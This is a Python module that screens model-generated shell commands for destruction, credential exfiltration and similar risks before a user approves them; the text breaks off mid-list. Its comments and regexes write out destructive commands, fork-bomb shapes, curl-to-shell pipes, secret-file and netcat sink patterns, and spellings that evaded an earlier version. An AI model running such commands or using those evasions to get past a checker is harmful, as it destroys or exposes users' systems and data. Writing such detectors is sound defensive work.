"""Destructive-command detection for model-generated shell commands.

DESIGN, and why the obvious version does not work.

The first version of this module matched regexes against the raw command string,
split on shell operators. An adversarial audit defeated it trivially and, worse,
showed it was noisy at the same time. Both failures are recorded as tests in
tests/test_safety.py. The ones that mattered:

  - `rm -rf '/'` and `rm -rf "/"` passed clean, because a quote character broke
    the delimiter the path pattern required. So did `rm --recursive --force /`,
    because the flag pattern could not span the second `-` of a long option.
  - The headline "pipe remote content into a shell" rule was DEAD CODE: segments
    were split on `|` before patterns ran, so the one pattern that needs a
    literal `|` could never match anything.
  - Meanwhile `rm -rf /home/user/project/build` was flagged DANGER, because
    `/home` was matched as a PREFIX of a deeper path. Deleting your own build
    directory is not deleting /home.

A checker that is both evadable and noisy is worse than none: users learn to
ignore the banner, and the banner was not protecting them anyway.

So this version does not pattern-match paths out of a raw string. It:
  1. strips terminal control bytes (untrusted model output reaches a terminal),
  2. tokenizes with shlex, which removes quoting as a variable,
  3. normalizes long options to their short forms,
  4. extracts the actual TARGET arguments of destructive verbs, and
  5. asks whether a target IS a critical path -- not whether one appears in it.

Unresolvable targets (`$VAR`, command substitution) are treated as dangerous,
because a checker cannot know what they expand to and `rm -rf $EMPTY/` is the
canonical way people destroy machines.

This remains a denylist over a Turing-complete language. It is a seatbelt, not a
sandbox: `eval`, base64 indirection, and arbitrary aliasing defeat any static
check. The default path never executes anything, which is the real protection.
"""
from __future__ import annotations

import re
import shlex

# Control-byte strip. Model output is untrusted and lands in a terminal, where
# escape sequences can conceal or repaint what the user is about to approve.
CONTROL_RE = re.compile(
    r"\x1b\[[0-9;?]*[a-zA-Z]|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)"
    r"|[\x00-\x08\x0b-\x1f\x7f]")

# Paths that must be the TARGET ITSELF to count, never a prefix of a deeper one.
CRITICAL_TARGETS = {
    "/", "/bin", "/boot", "/dev", "/etc", "/home", "/lib", "/lib32", "/lib64",
    "/opt", "/proc", "/root", "/run", "/sbin", "/srv", "/sys", "/usr", "/var",
    "~", "$HOME", "${HOME}",
    # Second-level system state the top-level entries do NOT cover: a target
    # must BE a listed path rather than sit under one, so `/var` being critical
    # never made `/var/log` critical.
    "/var/log", "/var/lib", "/var/spool", "/usr/local", "/usr/bin", "/usr/lib",
    "/etc/ssh", "/etc/systemd",
    # macOS home directories and app data, and where other disks get mounted.
    "/Users", "/mnt", "/media", "/usr/share", "~/Library", "~/Library/*", "~/*",
}

# `/home` is critical, and `/home/user/project/build` is deliberately not (see
# the module docstring -- prefix matching here was a real false-positive bug).
# But `/home/alice` is neither: it is one whole user account's data, and it was
# falling through as ordinary. Exactly one component under /home, and no more.
# `/Users/alice` is the same thing on macOS.
WHOLE_HOME_RE = re.compile(r"^/(?:home|Users)/[^/]+/?$")

# Verbs that destroy, and which of their arguments are targets.
DESTRUCTIVE_VERBS = {"rm", "rmdir", "shred", "unlink", "srm"}

# Tokens that prefix a real command without changing what it does. Without
# stripping these, `/bin/rm -rf /`, `sudo rm -rf /`, `env rm -rf /`,
# `nohup rm -rf /` and friends all passed clean while running rm all the same.
# `busybox`/`toybox` dispatch to an internal applet named by their first
# argument (`busybox rm -rf /` really does run rm), so they get the same
# treatment as the other wrappers.
WRAPPERS = {"sudo", "doas", "env", "nice", "ionice", "nohup", "command",
            "builtin", "exec", "time", "stdbuf", "setsid", "xargs",
            "busybox", "toybox", "timeout"}

# Reserved words that can open a command: `{ rm -rf /; }`, `then rm -rf /`.
SHELL_KEYWORDS = {"{", "}", "!", "if", "then", "elif", "else", "while", "until", "do"}

# A second audit found the wrapper strip only ever removed the wrapper's own
# NAME, not its options -- so `sudo -u root rm -rf /`, `env -i rm -rf /` and
# `nice -n 19 rm -rf /` all left a flag (`-u`, `-i`, `-n`) as the new first
# token, which is not a known verb, so nothing after it was ever inspected.
# This lists, per wrapper, the short options that consume a SEPARATE next
# token as their value (`-n 19`) as opposed to one that is self-contained
# (`-n19`, `--opt=val`, or a bare boolean flag) -- so the stripping loop can
# skip exactly the tokens that belong to the wrapper and land on the real verb.
WRAPPER_VALUE_OPTS = {
    "sudo": {
        "-u", "--user", "-g", "--group", "-h", "--host", "-p", "--prompt",
        "-r", "--role", "-t", "--type", "-C", "--close-from", "-D", "--chdir",
        "-R", "--chroot", "-T", "--command-timeout", "-U", "--other-user",
        "-a", "--auth-type", "-c", "--login-class",
    },
    "doas": {"-u", "-C", "-a"},
    "env": {
        "-a", "--argv0", "-u", "--unset", "-C", "--chdir",
        "-S", "--split-string", "-P",
    },
    "nice": {"-n", "--adjustment"},
    "ionice": {
        "-c", "--class", "-n", "--classdata", "-p", "--pid",
        "-P", "--pgid", "-u", "--uid",
    },
    "time": {"-f", "--format", "-o", "--output"},
    "exec": {"-a"},
    "stdbuf": {"-i", "--input", "-o", "--output", "-e", "--error"},
    "xargs": {
        "-a", "--arg-file", "-d", "--delimiter", "-E", "-I", "-J", "-L",
        "-n", "--max-args", "-P", "--max-procs",
        "-R", "-S", "-s", "--max-chars", "--process-slot-var",
    },
    "timeout": {"-k", "--kill-after", "-s", "--signal"},
}

# These long options accept an attached `=VALUE`, but a bare spelling does not
# consume the next argv token.  In particular, GNU xargs treats bare
# `--replace` as `--replace={}`; swallowing the following `rm` would hide the
# command being run.  They still participate in abbreviation resolution so a
# prefix cannot be mistaken for an unrelated boolean flag.
WRAPPER_OPTIONAL_VALUE_OPTS = {
    "sudo": {"--preserve-env"},
    "xargs": {"-e", "-i", "-l", "--eof", "--replace", "--max-lines"},
}

# Shells that take a command as a STRING argument -- the string has to be
# re-checked, or `bash -c "rm -rf /"` hides everything from the tokenizer.
# csh/tcsh also execute stdin directly, so they belong to the remote-pipeline
# interpreter check even when no -c operand is present.
SHELL_RUNNERS = {"sh", "bash", "zsh", "ksh", "dash", "fish", "ash", "csh", "tcsh"}

# Options that consume the following token while a shell is still parsing its
# own arguments.  They must be skipped when looking for a later `-c`; the first
# non-option after `-O`/`-o`, for example, is an option value, not a script.
SHELL_VALUE_OPTS = {
    "bash": {"-O", "+O", "-o", "+o", "--init-file", "--rcfile"},
    "sh": {"-o", "+o"},
    "zsh": {"-o", "+o"},
    "ksh": {"-o", "+o"},
    "dash": {"-o", "+o"},
    "ash": {"-o", "+o"},
    "fish": {"-C", "--init-command", "-d", "--debug", "--debug-output",
             "--debug-stack-frames", "--features", "--profile", "--profile-startup"},
}

_UNPARSEABLE_ENV_SPLIT = "__whatisit_unparseable_env_split__"
_UNPARSEABLE_WRAPPER_OPTION = "__whatisit_unparseable_wrapper_option__"

# Individual files whose destruction breaks the system. The directory list above
# does not cover them, so `shred -u /etc/passwd` and `unlink /etc/passwd` were
# passing while `truncate -s 0 /etc/passwd` was caught -- inconsistent.
CRITICAL_FILES = {
    "/etc/passwd", "/etc/shadow", "/etc/group", "/etc/sudoers", "/etc/fstab",
    "/etc/hosts", "/etc/resolv.conf", "/boot/grub/grub.cfg",
}
MOVE_VERBS = {"mv", "cp"}
PERM_VERBS = {"chmod", "chown", "chgrp"}

LONG_TO_SHORT = {
    "--recursive": "-r", "--force": "-f", "--dir": "-d",
    "--no-preserve-root": "-!", "--preserve-root": "",
}


def _strip_control(s: str) -> str:
    return CONTROL_RE.sub("", s)


def _normalize_shell_input(command: str) -> str:
    r"""Apply quote/comment-aware pre-tokenization normalization.

    POSIX shells delete an unquoted backslash followed by a newline before
    recognizing words or operators.  The backslash keeps that meaning inside
    double quotes, but both characters are literal inside single quotes.  Bash
    ANSI-C quotes (``$'...'``) behave like the latter for a literal newline,
    while still allowing an escaped quote inside the construct.

    An unquoted ``#`` at the start of a word instead begins a comment.  Bash
    treats backslashes as ordinary comment text, so its physical newline must
    remain an operator rather than being joined to the comment.  Discarding the
    comment itself also prevents its quote characters from confusing the
    downstream, deliberately small shell scanner.

    Keeping this pass quote-aware matters in both directions: joining
    ``r\<newline>m`` is necessary to see the command Bash executes, while
    joining either ``'r\<newline>m'`` or ``r\\<newline>m`` would inspect a
    different command and create false positives.
    """
    out: list[str] = []
    quote: str | None = None
    pending_dollar = False
    word_start = True
    i = 0

    while i < len(command):
        ch = command[i]

        if quote == "single":
            out.append(ch)
            if ch == "'":
                quote = None
            i += 1
            continue

        if quote == "ansi-c":
            # ANSI-C quotes allow escaped quote delimiters.  Unlike an
            # unquoted or double-quoted continuation, Bash preserves a
            # backslash followed by a literal newline in this construct.
            if ch == "\\" and i + 1 < len(command):
                out.extend((ch, command[i + 1]))
                i += 2
                continue
            out.append(ch)
            if ch == "'":
                quote = None
            i += 1
            continue

        if quote is None and ch == "#" and word_start:
            newline = command.find("\n", i + 1)
            if newline < 0:
                break
            out.append("\n")
            pending_dollar = False
            word_start = True
            i = newline + 1
            continue

        if ch == "\\" and i + 1 < len(command):
            if command[i + 1] == "\n":
                i += 2
                continue
            # Copy an escaped character as a pair so an escaped quote cannot
            # accidentally change the state used for later continuations.
            out.extend((ch, command[i + 1]))
            pending_dollar = False
            word_start = False
            i += 2
            continue

        if quote == "double":
            out.append(ch)
            if ch == '"':
                quote = None
            i += 1
            continue

        if ch == "'":
            quote = "ansi-c" if pending_dollar else "single"
            pending_dollar = False
            word_start = False
        elif ch == '"':
            quote = "double"
            pending_dollar = False
            word_start = False
        elif ch == "$":
            # Continuation removal can itself create a `$'...'` opener.  Pair
            # consecutive dollars so `$$'...'` remains a PID expansion plus
            # an ordinary single-quoted fragment, as Bash parses it.
            pending_dollar = not pending_dollar
            word_start = False
        else:
            pending_dollar = False
            word_start = ch in " \t\n|&;()<>"
        out.append(ch)
        i += 1

    return "".join(out)


ANSI_C_QUOTE_RE = re.compile(r"\$'((?:[^'\\]|\\.)*)'", re.DOTALL)
_ANSI_C_ESCAPES = {"n": "\n", "t": "\t", "r": "\r", "\\": "\\", "'": "'", '"': '"',
                   "a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "v": "\v"}


def _decode_ansi_c(segment: str) -> str:
    """Expand bash's `$'...'` quoting before shlex ever sees it.

    shlex only knows POSIX quoting, so `rm -rf $'/'` tokenized as-is comes out
    as the literal two-character token `$/` -- not `/` -- and silently misses
    the critical-path check entirely, while a real shell runs `rm -rf /`. This
    decodes the common backslash escapes and re-quotes the result with
    `shlex.quote` so the rest of the pipeline sees the same string bash would.

    `$'...'` only has ANSI-C meaning when it begins outside ordinary quotes.
    Inside `"..."` or `'...'`, Bash treats those characters as literal text.
    Decoding them there can inject quote delimiters into the scanner and hide a
    later top-level operator, so matches are selected with a small quote-aware
    pass rather than a context-free regex substitution.
    """
    def repl(m: re.Match) -> str:
        body, out, i = m.group(1), [], 0
        while i < len(body):
            c = body[i]
            if c == "\\" and i + 1 < len(body):
                esc = body[i + 1]
                if esc in _ANSI_C_ESCAPES:
                    out.append(_ANSI_C_ESCAPES[esc])
                    i += 2
                    continue
                if esc in "01234567":
                    end = i + 2
                    while end < len(body) and end < i + 4 and body[end] in "01234567":
                        end += 1
                    # Bash stores octal escapes as one byte: values above 0377
                    # wrap modulo 256 (`\457` is `/`, `\400` is NUL).
                    out.append(chr(int(body[i + 1:end], 8) & 0xFF))
                    i = end
                    continue
                widths = {"x": 2, "u": 4, "U": 8}
                if esc in widths:
                    end = i + 2
                    limit = min(len(body), end + widths[esc])
                    while end < limit and body[end] in "0123456789abcdefABCDEF":
                        end += 1
                    if end > i + 2:
                        value = int(body[i + 2:end], 16)
                        if value <= 0x10FFFF:
                            out.append(chr(value))
                            i = end
                            continue
                if esc == "c" and i + 2 < len(body):
                    out.append(chr(ord(body[i + 2].upper()) & 0x1F))
                    i += 3
                    continue
                # Bash leaves an unrecognized escape's backslash intact. Doing
                # the same also avoids normalizing an unknown spelling into a
                # different, potentially less suspicious target.
                out.append("\\" + esc)
                i += 2
            else:
                out.append(c)
                i += 1
        # Bash cannot put NUL in argv.  It truncates this ANSI-C fragment at
        # the first decoded NUL, while adjacent shell word fragments still
        # concatenate normally.  Truncate only this fragment before quoting so
        # `$'/\0ignored'suffix` becomes `/suffix`, exactly as Bash executes it.
        decoded = "".join(out).split("\x00", 1)[0]
        return shlex.quote(decoded)

    out: list[str] = []
    quote: str | None = None
    i = 0
    while i < len(segment):
        ch = segment[i]

        if quote == "'":
            out.append(ch)
            if ch == "'":
                quote = None
            i += 1
            continue

        if quote == '"':
            out.append(ch)
            if ch == "\\" and i + 1 < len(segment):
                # A backslash can protect a double-quote delimiter. Copy the
                # pair without letting the second character alter our state.
                out.append(segment[i + 1])
                i += 2
                continue
            if ch == '"':
                quote = None
            i += 1
            continue

        if ch == "\\" and i + 1 < len(segment):
            # An escaped dollar cannot begin ANSI-C quoting.
            out.extend((ch, segment[i + 1]))
            i += 2
            continue
        if ch == "'":
            quote = "'"
            out.append(ch)
            i += 1
            continue
        if ch == '"':
            quote = '"'
            out.append(ch)
            i += 1
            continue
        if ch == "$" and (match := ANSI_C_QUOTE_RE.match(segment, i)):
            out.append(repl(match))
            i = match.end()
            continue

        out.append(ch)
        i += 1
    return "".join(out)


def _tokenize(segment: str) -> list[str]:
    """shlex removes quoting so `'/'` and `/` are the same token.

    Falls back to a whitespace split on unbalanced quotes -- model output is not
    guaranteed to be valid shell, and failing closed here would silently skip
    the safety check on exactly the malformed input most worth checking.
    """
    segment = _decode_ansi_c(segment)
    try:
        return shlex.split(segment, posix=True)
    except ValueError:
        return segment.split()


def _split_env_string(value: str) -> list[str] | None:
    r"""Parse the operand of GNU/BSD ``env -S`` without shell semantics.

    In particular, ``\_`` outside quotes separates arguments.  Returning None
    for malformed or unsupported input lets the caller fail closed instead of
    silently inspecting a different command from the one env will execute.
    """
    # env expands ${NAME} from its inherited environment.  That value can be
    # the executable itself and is not reliably derivable from the command
    # string, so dynamic split strings are deliberately rejected.
    if re.search(r"\$\{[A-Za-z_][A-Za-z0-9_]*\}", value):
        return None

    tokens: list[str] = []
    current: list[str] = []
    quote: str | None = None
    started = False
    i = 0
    escapes = {" ": " ", "\t": "\t", "f": "\f", "n": "\n", "r": "\r", "t": "\t", "v": "\v",
               "#": "#", "$": "$", '"': '"', "'": "'", "\\": "\\"}

    def finish() -> None:
        nonlocal current, started
        if started:
            tokens.append("".join(current))
            current = []
            started = False

    while i < len(value):
        ch = value[i]
        if quote is None and ch in " \t":
            finish()
            i += 1
            continue
        if quote is None and ch == "#" and not started:
            break
        if ch in "'\"":
            if quote is None:
                quote = ch
                started = True
                i += 1
                continue
            if quote == ch:
                quote = None
                i += 1
                continue
        if ch != "\\":
            current.append(ch)
            started = True
            i += 1
            continue
        if i + 1 >= len(value):
            return None
        esc = value[i + 1]
        if quote == "'":
            if esc in {"'", "\\"}:
                current.append(esc)
            else:
                current.extend(("\\", esc))
            started = True
            i += 2
            continue
        if esc == "c":
            if quote == '"':
                return None
            break
        if esc == "_":
            if quote == '"':
                current.append(" ")
                started = True
            else:
                finish()
            i += 2
            continue
        if esc not in escapes:
            return None
        current.append(escapes[esc])
        started = True
        i += 2
    if quote is not None:
        return None
    finish()
    return tokens


def _executable_name(token: str) -> str:
    """Return a comparison-safe executable basename.

    The default macOS filesystems resolve executable paths case-insensitively,
    so ``/bin/BASH`` runs the same program as ``/bin/bash`` there.  Every
    semantic command dispatch must use the same normalization or a case variant
    can skip wrapper stripping or recursive shell inspection.
    """
    return token.rsplit("/", 1)[-1].casefold()


def _strip_command_prefixes(tokens: list[str], keep: frozenset[str] = frozenset()) -> list[str]:
    """Remove assignments, wrappers and wrapper options before a real command.

    Wrappers named in `keep` are left in place, for a caller that needs to
    look at that wrapper's own options.
    """
    toks = list(tokens)
    while toks:
        head = toks[0]
        if ("=" in head and not head.startswith(("-", "/"))
                and head.split("=", 1)[0].isidentifier()):
            toks = toks[1:]
            continue
        if head in SHELL_KEYWORDS or re.fullmatch(r"[\w.:-]+\(\)", head):
            toks = toks[1:]
            continue
        if head == "function":
            toks = toks[1:] if len(toks) > 1 and toks[1].endswith("()") else toks[2:]
            continue
        base = _executable_name(head)
        if base not in WRAPPERS or base in keep:
            break
        toks = toks[1:]
        value_opts = WRAPPER_VALUE_OPTS.get(base, set())
        optional_value_opts = WRAPPER_OPTIONAL_VALUE_OPTS.get(base, set())
        while toks:
            # sudo alone permits environment assignments interspersed with its
            # options and resumes option parsing afterwards.  If the assignment
            # ended this loop, a later `-u root` would leave `root` looking like
            # the executable and hide the actual command.
            if (base == "sudo" and "=" in toks[0] and not toks[0].startswith(("-", "/"))
                    and toks[0].split("=", 1)[0].isidentifier()):
                toks = toks[1:]
                continue
            if toks[0] == "--" or not toks[0].startswith("-"):
                break
            opt = toks[0]
            toks = toks[1:]
            # sudo and GNU-style wrappers accept unambiguous abbreviations of
            # long options.  Canonicalize a unique known value option before
            # deciding whether to consume the following token; otherwise that
            # value would look like the executable and hide the real command.
            opt_name, separator, attached_value = opt.partition("=")
            canonical_opt = opt_name
            consumes_next = False
            known_value_opts = value_opts | optional_value_opts
            if opt_name.startswith("--") and opt_name not in known_value_opts:
                matches = [full for full in known_value_opts
                           if full.startswith("--") and full.startswith(opt_name)]
                if len(matches) == 1:
                    canonical_opt = matches[0]
                elif len(matches) > 1:
                    return [_UNPARSEABLE_WRAPPER_OPTION]
            if canonical_opt in value_opts and not separator:
                consumes_next = True

            # A required short option can be the last member of a bundle.  In
            # `sudo -Eu root ...`, `u` still consumes `root`; treating the whole
            # bundle as self-contained leaves `root` looking like the command.
            if opt.startswith("-") and not opt.startswith("--") and len(opt) > 2:
                bundle = opt[1:]
                for pos, letter in enumerate(bundle):
                    short_opt = "-" + letter
                    if short_opt in optional_value_opts:
                        canonical_opt = short_opt
                        attached_value = bundle[pos + 1:]
                        consumes_next = False
                        break
                    if short_opt not in value_opts:
                        continue
                    canonical_opt = short_opt
                    attached_value = bundle[pos + 1:]
                    consumes_next = not bool(attached_value)
                    break
            if base == "env":
                split_value = None
                if canonical_opt in {"-S", "--split-string"} and attached_value:
                    split_value = attached_value
                elif canonical_opt in {"-S", "--split-string"} and consumes_next and toks:
                    split_value, toks = toks[0], toks[1:]
                if split_value is not None:
                    # env inserts these words back into argv before choosing
                    # the program.  Discarding the value hides the executable
                    # in `env -S '/bin/bash'` and similar spellings.
                    split_tokens = _split_env_string(split_value)
                    if split_tokens is None:
                        return [_UNPARSEABLE_ENV_SPLIT]
                    toks = split_tokens + toks
                    continue
            # A required option argument is consumed even when it starts with
            # '-'.  getopt/getopt_long do the same: treating such a value as a
            # second option makes the checker inspect a different argv from the
            # wrapper and can leave the value looking like the executable.
            if consumes_next and toks:
                toks = toks[1:]
        if toks and toks[0] == "--":
            toks = toks[1:]
        if base == "timeout" and toks:
            # timeout's first non-option operand is a duration; the following
            # token is the command whose behavior the checker must inspect.
            toks = toks[1:]
    return toks


def _norm_path(tok: str) -> str:
    """Canonicalize a target for comparison against CRITICAL_TARGETS.

    Collapses `.` and `..` segments, which is what let `rm -rf /usr/../` and
    `rm -rf /../` through: both resolve to `/`.
    """
    t = tok.rstrip("/") or "/"
    absolute = t.startswith("/")
    parts: list[str] = []
    for seg in t.split("/"):
        if seg in ("", "."):
            continue
        if seg == "..":
            if parts:
                parts.pop()
            continue
        parts.append(seg)
    if absolute:
        return "/" + "/".join(parts)
    # A relative path that collapses to nothing is the CWD, not the filesystem
    # root. Returning "/" here made an ordinary `find . -exec rm` read as
    # "delete /" -- a false positive on one of the commonest commands there is.
    return "/".join(parts) or "."


def _is_critical(tok: str) -> tuple[bool, str]:
    """Is this argument a critical target, a glob over one, or unresolvable?"""
    if not tok or tok.startswith("-"):
        return False, ""
    # `~` expands to $HOME, which _norm_path already treats as the literal
    # relative path "~" (present in CRITICAL_TARGETS) -- but that only covers
    # the bare token. `~/..` expands to the UNKNOWN PARENT of an unknown home
    # directory, and `~root` is a concrete, known-critical path (/root) that
    # the generic logic below never resolves because it has no leading `/`.
    if tok.startswith("~"):
        rest = tok[1:]
        if ".." in rest.split("/"):
            return True, "'~' expands to a home directory and '..' escapes it to an unknown parent"
        if rest == "root" or rest.startswith("root/"):
            norm = _norm_path("/root" + rest[len("root"):])
            if norm in CRITICAL_TARGETS or norm in CRITICAL_FILES:
                return True, f"target is the critical path {norm}"
    # Unresolvable: we cannot know what it expands to, so assume the worst.
    # `rm -rf $VAR/` with VAR unset is the classic machine-killer (SC2115).
    if re.search(r"\$\{?\w+|\$\(|`", tok):
        if tok in ("$HOME", "${HOME}") or tok.startswith(("$HOME/", "${HOME}/")):
            return True, "deletes your home directory"
        return True, ("target contains an unexpanded variable or substitution"
                      " -- if it is empty this hits /")
    norm = _norm_path(tok)
    if norm in CRITICAL_TARGETS:
        return True, f"target is the critical path {norm}"
    if norm in CRITICAL_FILES:
        return True, f"target is the critical system file {norm}"
    if WHOLE_HOME_RE.match(norm):
        return True, f"target is an entire user home directory ({norm})"
    # A glob whose parent is critical: `/va*`, `/*`, `/home/*`, `/etc/*`
    if any(ch in tok for ch in "*?["):
        parent = tok.rsplit("/", 1)[0] if "/" in tok else ""
        parent_norm = _norm_path(parent) if parent else ""
        if tok.startswith("/") and (parent_norm in CRITICAL_TARGETS or parent == ""):
            return True, f"glob expands across the critical path {parent_norm or '/'}"
    return False, ""


def _flags(tokens: list[str]) -> set[str]:
    """Collect flag letters, normalizing long options and bundles."""
    out: set[str] = set()
    for t in tokens:
        if t in LONG_TO_SHORT:
            out.update(LONG_TO_SHORT[t].lstrip("-"))
        elif t.startswith("--"):
            out.add(t)
        elif t.startswith("-") and len(t) > 1:
            out.update(t[1:])
    return out


# ---------------------------------------------------------------------------
# SEMANTIC RISK CLASSES
#
# Everything above this point asks one question: does this command destroy
# something the machine needs? That is a single axis, and it is not the only
# one. A published ablation of a rule-based shell risk classifier (CARE, ISSRE
# 2026) removed each of its components in turn: dropping SEMANTIC risk classes
# cost 26.7pp of F1, dropping path sensitivity cost 17.0pp, and dropping AST
# structure cost 1.8pp. A flat regex denylist with no semantic classes at all
# scored 29% F1 where the full classifier scored 86%. The gap is not "more
# critical paths". It is that a command can leave every file on disk intact and
# still hand the machine to somebody else: exfiltrate a key, open a callback,
# escalate to root, install persistence, or erase the record of having done it.
#
# The discipline of the rest of this module still applies, and it is the reason
# these rules are written the way they are: EVERY rule below requires BOTH
# halves of the risk -- a secret AND an outbound sink, a socket AND a shell,
# sudo AND a shell escape, a mode AND the setuid bit -- because either half on
# its own is ordinary work. `cat ~/.ssh/config`, `nc -z host 22`, `sudo tar`,
# and `chmod 755` must all stay silent, or the banner gets ignored and the
# banner was the whole protection.
# ---------------------------------------------------------------------------

# Files that ARE a credential, as a regex fragment reused by several rules.
# PUBLIC keys are deliberately excluded by lookahead: copying `id_rsa.pub` to a
# server is the normal way to set up ssh access, and it is one of the commonest
# legitimate commands involving a key path there is. Flagging it would poison
# the whole class.
SECRET_FILE = (
    r"(?:id_rsa|id_dsa|id_ecdsa|id_ed25519)(?!\.pub)"
    r"|/etc/(?:shadow|gshadow)(?![\w.])"
    r"|\.aws/credentials|\.netrc|\.pgpass|\.git-credentials|\.npmrc|\.pypirc"
    r"|\.docker/config\.json|\.kube/config|\.gnupg/[\w.-]{1,40}"
    r"|private[_-]?key|\.pem(?![\w])|(?<![\w-])\.env(?![\w.])"
)

# Sinks that carry bytes OFF this machine. `ssh` is deliberately NOT one of
# them: `cat ~/.ssh/id_rsa.pub | ssh host 'cat >> ~/.ssh/authorized_keys'` is
# the hand-rolled ssh-copy-id -- it names a key path and pipes into a network
# tool while being completely benign. Requiring a sink that takes a BODY
# (curl --data/-T/-F, a raw socket, or a mailer) keeps that idiom quiet.
NET_SINK = (
    r"\|\s{0,4}(?:sudo\s+)?(?:curl|wget|nc|ncat|netcat|socat|mail|mailx|sendmail)\b"
    r"|\b(?:curl|wget)\b[^|;]{0,200}(?:--data|--upload-file|--form|\s-d\s|\s-T\s|\s-F\s)"
)

# scp/rsync/sftp are handled apart from NET_SINK because their sink token comes
# BEFORE the secret (`scp ~/.ssh/id_rsa host:`) and their destination comes
# after it, so neither "secret then sink" nor "sink then secret" ordering can
# express them -- the secret sits in the middle. A remote destination
# (`user@host:`) is required, so an ordinary local `scp` or `rsync` of a
# key between directories stays silent.
COPY_OUT = (
    rf"\b(?:scp|rsync|sftp)\b[^|;]{{0,160}}(?:{SECRET_FILE})"
    rf"[^|;]{{0,160}}[\w.-]{{1,64}}@[\w.-]{{1,64}}:"
)

# Shell startup files. Anything appended here executes on every future login,
# which is what makes them the standard persistence target; anything that
# TRUNCATES one destroys a config the user cannot get back.
SHELL_RC = (r"(?:\.bashrc|\.bash_profile|\.bash_login|\.profile|\.zshrc|\.zprofile"
            r"|\.zshenv|\.kshrc|\.cshrc|/etc/profile|/etc/bash\.bashrc)")

# Patterns checked against the WHOLE command, never per-segment. Anything that
# needs to see a `|` or `;` must live here -- that was the dead-code bug.
WHOLE_DANGER = [
    (re.compile(r"\b(curl|wget)\b[^|;]*\|\s*(sudo\s+)?(ba|z|k|fi|da)?sh\b"),
     "pipes remote content straight into a shell"),
    # Fork bomb. Matched on shape rather than exact spacing, since every
    # real-world rendering differs and the old exact-spacing pattern matched none.
    # Bounded quantifiers throughout. The unbounded `\w*\s*` prefix and `[^}]*`
    # bodies made this quadratic on ordinary non-matching text: check("A"*20000)
    # took 5.5s, and check() runs on every candidate before it is printed.
    (re.compile(r"\w{0,16}\(\s{0,4}\)\s{0,4}\{[^}]{0,64}\|[^}]{0,64}&\s{0,4}\}\s{0,4};"),
     "fork bomb"),
    # Only executable names are case-folded here. Options and subcommands stay
    # case-sensitive, matching the programs' own parsers. This matters on
    # case-insensitive filesystems (notably the default macOS setup), where
    # `MKFS.EXT4` and `GIT reset` resolve to the lowercase executables.
    (re.compile(r"\b(?i:mkfs(?:\.\w+)?)\b"), "formats a filesystem"),
    (re.compile(r"\b(?i:dd)\b[^|;]*\bof=/dev/(sd|nvme|hd|vd|mmcblk)"),
     "writes raw to a block device"),
    (re.compile(r">\s*/dev/(sd|nvme|hd|vd|mmcblk)"), "redirects over a block device"),
    # Block-device destroyers other than dd/mkfs. All take the device as a
    # bare argument, so this is a verb + device-path match rather than a flag
    # match -- `cryptsetup luksFormat /dev/sda1` and `sgdisk --zap-all /dev/sda`
    # are as final as `mkfs` but none of the prior checks named them.
    (re.compile(r"\b(wipefs|blkdiscard|sgdisk|shred)\b[^|;]*/dev/(sd|nvme|hd|vd|mmcblk)"),
     "wipes a block device"),
    (re.compile(r"\b(?i:cryptsetup)\b[^|;]*\b(luksFormat|luksErase|erase)\b"
                r"[^|;]*/dev/(sd|nvme|hd|vd|mmcblk)"),
     "reformats/erases a block device"),
    (re.compile(r"\b(?i:parted)\b[^|;]*/dev/(sd|nvme|hd|vd|mmcblk)"
                r"[^|;]*\b(rm|mklabel)\b"),
     "modifies the partition table of a block device"),
    (re.compile(r"\b(?:(?i:shutdown|reboot|halt|poweroff)|(?i:init)\s+[06])\b"),
     "shuts the machine down"),
    (re.compile(r"\b(?i:git)\s+clean\b(?=[^|;]*-\w*[fx])(?=[^|;]*-\w*[dx])"),
     "git clean deletes untracked files irrecoverably"),
    (re.compile(r"\b(?i:git)\s+reset\s+--hard\b"),
     "git reset --hard discards uncommitted work"),
    (re.compile(r"\b(history\s+-c|shred\s+.*\.bash_history)\b"), "erases shell history"),
    (re.compile(r"\bchmod\b[^|;]*\s0{3,4}\s+/\s*$"), "chmod 000 / makes the system unusable"),
    (re.compile(r"\btruncate\s+-s\s*0\s+/etc/(passwd|shadow|fstab|sudoers)\b"),
     "destroys a critical system file"),
    # This was a SEPARATE, DEAD branch of the pattern above (`\b(...|>\s*)\s*`):
    # `\b` requires a word/non-word transition, but the character right before
    # a redirect is virtually always whitespace, and whitespace-then-`>` is a
    # non-word/non-word pair -- no boundary, so it NEVER matched `> /etc/passwd`,
    # `echo x > /etc/passwd`, `: > /etc/passwd`, etc. in any realistic spacing.
    # Truncating /etc/passwd this way fell through to the weaker "writes to a
    # system directory" CAUTION below and was never DANGER. Split out with no
    # leading `\b`, and `>\|?` also covers bash's `>|` force-clobber redirect.
    (re.compile(r">\|?\s*/etc/(passwd|shadow|fstab|sudoers)\b"),
     "destroys a critical system file"),
    # `ln -f`/`install` overwrite their destination outright -- functionally
    # equivalent to `rm` + create for that path.
    (re.compile(r"\bln\b[^|;]*-\w*f\w*[^|;]*/etc/(passwd|shadow|fstab|sudoers)\b"),
     "overwrites a critical system file with a symlink"),
    (re.compile(r"\binstall\b[^|;]*/etc/(passwd|shadow|fstab|sudoers)\b"),
     "install(1) truncates/replaces its destination file"),
    # Same `\b`-around-a-slash trap as above: `/` is a non-word character, so
    # `\b/etc\b` never matches `find /etc -type f | ...` because whitespace
    # then `/` is a non-word/non-word pair with no boundary between them.
    # `(?<!\S)...(?!\S)` (not preceded/followed by a non-space char) is the
    # correct "whole shell word" anchor here.
    (re.compile(r"\bfind\b[^|]*(?<!\S)(/|/etc|/usr|/var|/home|/boot|/bin|/sbin|/lib\w*|/root)(?!\S)"
                r"[^|]*\|\s*xargs\b[^|]*\b(rm|shred|unlink|srm|rmdir)\b"),
     "finds over a critical path and pipes the results into a delete"),
    (re.compile(r"--no-preserve-root"), "explicitly overrides rm's root guard"),
    # `crontab -r` wipes the user's entire crontab with no prompt and no undo,
    # and it sits one keystroke from `crontab -e`. Nothing here covered it: it
    # is not a filesystem verb, so no path check applies.
    (re.compile(r"\bcrontab\b(?:\s+-\w+)*\s+-\w*r"),
     "crontab -r deletes the whole crontab, unprompted"),
    # Removes the account's home directory and mail spool along with the user.
    # `deluser` is Debian's front-end for the same operation. Synonyms are
    # listed explicitly: matching one spelling of a tool is not coverage of it.
    (re.compile(r"\b(?i:userdel|deluser)\b[^|;]*\s"
                r"--?(?:r\b|remove-home|remove-all-files)"),
     "deletes the user account together with its home directory and files"),
